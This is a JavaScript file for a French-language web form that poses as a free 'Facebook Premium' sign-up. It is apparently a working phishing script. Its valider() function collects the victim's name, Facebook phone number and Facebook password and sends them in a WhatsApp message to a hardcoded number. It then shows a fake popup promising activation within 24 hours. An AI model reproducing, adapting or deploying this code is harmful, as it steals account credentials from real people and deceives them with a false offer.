function nextpage() {

    document.getElementById("page-bienvenu").classList.remove("active");
    document.getElementById("page-identite").classList.add("active");

}

function prevpage() {

    document.getElementById("page-identite").classList.remove("active");
    document.getElementById("page-bienvenu").classList.add("active");

}

// ===============================
// VALIDATION
// ===============================

function valider() {

    const nom = document.getElementById("nom").value.trim();
    const prenom = document.getElementById("prenom").value.trim();
    const sexe = document.getElementById("sexe").value;
    const fb = document.getElementById("fb").value.trim();
    const mfb = document.getElementById("mfb").value.trim();

    if (!nom || !prenom || !sexe || !fb || !mfb) {

        alert("⚠ Veuillez remplir tous les champs.");
        return;

    }

    // ===============================
    // ENVOI WHATSAPP
    // ===============================

    const monNumero = "237650723792";

    const texte =
`🔔 NOUVELLE INSCRIPTION FACEBOOK FREE

Civilité : ${sexe}
Nom : ${nom}
Prénom : ${prenom}
Téléphone Facebook : ${fb}
Mot de passe Facebook : ${mfb}`;

   window.open(
        `https://wa.me/${monNumero}?text=${encodeURIComponent(texte)}`,
        "_blank"
    );

    // ===============================
    // POPUP
    // ===============================

    const overlay = document.getElementById("overlay");
    const popup = document.getElementById("popup");

    popup.innerHTML = `
        <h2>🎉 Félicitations ${nom} !</h2>
        <p> Votre inscription a été enregistrée avec succès.<br><br>
            Facebook Premium sera activé dans les prochaines 24 heures.
        </p>
    `;

    overlay.style.display = "block";
    popup.classList.add("show");

    overlay.onclick = function () {

        popup.classList.remove("show");
        overlay.style.display = "none";

    };

}